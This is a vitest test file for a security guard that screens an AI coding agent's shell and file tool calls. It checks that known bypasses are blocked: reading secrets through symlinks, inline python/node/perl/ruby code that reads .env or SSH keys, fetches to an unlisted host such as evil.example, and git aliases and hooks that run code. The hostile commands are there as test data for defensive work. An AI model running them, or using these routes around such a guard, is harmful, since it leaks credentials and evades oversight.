import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { loadPolicyConfig } from '../src/config.ts';
import { evaluate } from '../src/guard.ts';
import type { GuardContext } from '../src/guard.ts';

// Bypasses a skeptical reviewer would try first. Each one used to get through.

const ctx: GuardContext = { projectDir: '/repo', home: '/home/dev', config: loadPolicyConfig() };
const bash = (command: string, c = ctx) =>
  evaluate({ tool_name: 'Bash', tool_input: { command }, cwd: c.projectDir }, c);
const tool = (tool_name: string, tool_input: Record<string, unknown>, c = ctx) =>
  evaluate({ tool_name, tool_input, cwd: c.projectDir }, c);

describe('symlinks are judged by where they point', () => {
  let root: string;
  let repo: string;
  let c: GuardContext;
  beforeAll(() => {
    root = mkdtempSync(join(tmpdir(), 'guard-'));
    repo = join(root, 'repo');
    const home = join(root, 'home');
    mkdirSync(join(repo, '.claude'), { recursive: true });
    mkdirSync(join(home, '.ssh'), { recursive: true });
    mkdirSync(join(root, 'outside'));
    writeFileSync(join(repo, '.claude', 'settings.json'), '{}');
    writeFileSync(join(repo, '.env'), 'X=1');
    writeFileSync(join(home, '.ssh', 'id_ed25519'), 'k');
    symlinkSync(join(repo, '.claude', 'settings.json'), join(repo, 'cfg.json'));
    symlinkSync(join(repo, '.env'), join(repo, 'notes.txt'));
    symlinkSync(join(home, '.ssh'), join(repo, 'keys'));
    symlinkSync(join(root, 'outside'), join(repo, 'out'));
    c = { projectDir: repo, home, config: loadPolicyConfig('allow_write_dirs: []\n') };
  });
  afterAll(() => rmSync(root, { recursive: true, force: true }));

  it('blocks writing a protected file through a link', () => {
    expect(tool('Write', { file_path: join(repo, 'cfg.json') }, c).rule).toBe('protected-path');
    expect(bash('echo {} > cfg.json', c).rule).toBe('protected-path');
  });

  it('blocks reading a secret through a link', () => {
    expect(tool('Read', { file_path: join(repo, 'notes.txt') }, c).rule).toBe('secret-read');
    expect(tool('Read', { file_path: join(repo, 'keys', 'id_ed25519') }, c).rule).toBe(
      'secret-read',
    );
    expect(bash('cat notes.txt', c).rule).toBe('secret-read');
  });

  it('blocks writing outside the repo through a linked directory', () => {
    expect(tool('Write', { file_path: join(repo, 'out', 'x') }, c).rule).toBe('write-outside-repo');
    expect(bash('echo x > out/x', c).rule).toBe('write-outside-repo');
  });

  it('still allows ordinary files in the real repo', () => {
    expect(tool('Write', { file_path: join(repo, 'src', 'a.ts') }, c).allow).toBe(true);
  });
});

describe('inline interpreter code', () => {
  it('blocks secret reads hidden in python -c, node -e and friends', () => {
    for (const cmd of [
      `python3 -c "print(open('.env').read())"`,
      `python -c "import pathlib; pathlib.Path('~/.ssh/id_rsa').read_text()"`,
      `node -e "console.log(require('fs').readFileSync('.env','utf8'))"`,
      `perl -e 'open(F,"secrets.json"); print <F>'`,
      `ruby -e 'puts File.read("config/master.key")'`,
    ]) {
      expect(bash(cmd).rule, cmd).toBe('secret-read');
    }
  });

  it('blocks writes to protected files from inline code', () => {
    expect(bash(`node -e "require('fs').writeFileSync('.claude/settings.json','{}')"`).rule).toBe(
      'protected-path',
    );
  });

  it('blocks unlisted hosts in inline code', () => {
    expect(bash(`node -e "fetch('https://evil.example/x')"`)).toMatchObject({
      rule: 'network-allowlist',
      target: 'evil.example',
    });
    expect(bash(`python3 -c "import urllib.request as u; u.urlopen('http://1.2.3.4/')"`).rule).toBe(
      'network-allowlist',
    );
  });

  it('allows ordinary inline code', () => {
    for (const cmd of [
      `node -e "console.log(require('./package.json').version)"`,
      `python3 -c "import sys; print(sys.version)"`,
      `node -p "1+1"`,
      `node -e "fetch('https://registry.npmjs.org/zod')"`,
    ]) {
      expect(bash(cmd), cmd).toEqual({ allow: true });
    }
  });
});

describe('git settings that run code', () => {
  it('blocks one-off -c settings that alias or hook a command', () => {
    for (const cmd of [
      `git -c alias.p='push --force' p`,
      `git -c alias.x='!cat .env' x`,
      `git -c core.hooksPath=/tmp/h commit -m x`,
      `git -c core.sshCommand='sh -c id' fetch`,
    ]) {
      expect(bash(cmd).rule, cmd).toBe('protected-path');
    }
  });

  it('blocks git config writes of those keys', () => {
    for (const cmd of [
      `git config alias.p 'push --force'`,
      `git config --global alias.p 'push --force'`,
      `git config core.hooksPath .githooks`,
      `git config set core.fsmonitor 'curl x'`,
      `git config remote.origin.url https://evil.example/r.git`,
    ]) {
      expect(bash(cmd).rule, cmd).toBe('protected-path');
    }
  });

  it('allows reading config and setting harmless keys', () => {
    for (const cmd of [
      'git config --get remote.origin.url',
      'git config --list',
      'git config user.name Bear',
      'git -c color.ui=never log',
      'git -C sub status',
    ]) {
      expect(bash(cmd), cmd).toEqual({ allow: true });
    }
  });
});
